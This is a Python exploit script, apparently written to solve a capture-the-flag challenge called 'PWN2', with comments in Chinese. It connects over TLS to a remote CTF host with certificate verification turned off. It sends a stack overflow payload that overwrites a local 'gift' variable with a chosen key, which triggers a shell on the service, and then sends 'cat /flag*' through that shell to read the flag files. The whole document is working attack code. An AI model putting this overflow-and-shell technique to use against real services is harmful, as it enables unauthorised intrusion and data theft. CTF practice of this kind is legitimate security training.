#!/usr/bin/env python3
# PWN2 远程打靶 —— 宿主机直连（标准库），栈变量覆盖 gift
import socket, ssl, time, struct, sys

host = "wmqveaxoez3y3rne25j66vfssm.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997

key = 0x12345678
payload  = b"A" * 188                    # buf1[0..187]
payload += struct.pack("<I", key)        # buf1[188..191] -> gift
payload += b"B" * 80                     # buf2 filler (passcode)
payload += str(key).encode() + b"\n"     # scanf("%d")

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)
s.settimeout(5)

s.sendall(payload)                        # 一次性三段，避免 read 竞态
time.sleep(0.5)                           # 等 system("/bin/sh")
s.sendall(b"cat /flag* 2>&1; echo DONE\n")
time.sleep(1)
out = b""
s.settimeout(2)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
sys.stdout.buffer.write(b"=== OUTPUT ===\n" + out + b"\n")
s.close()
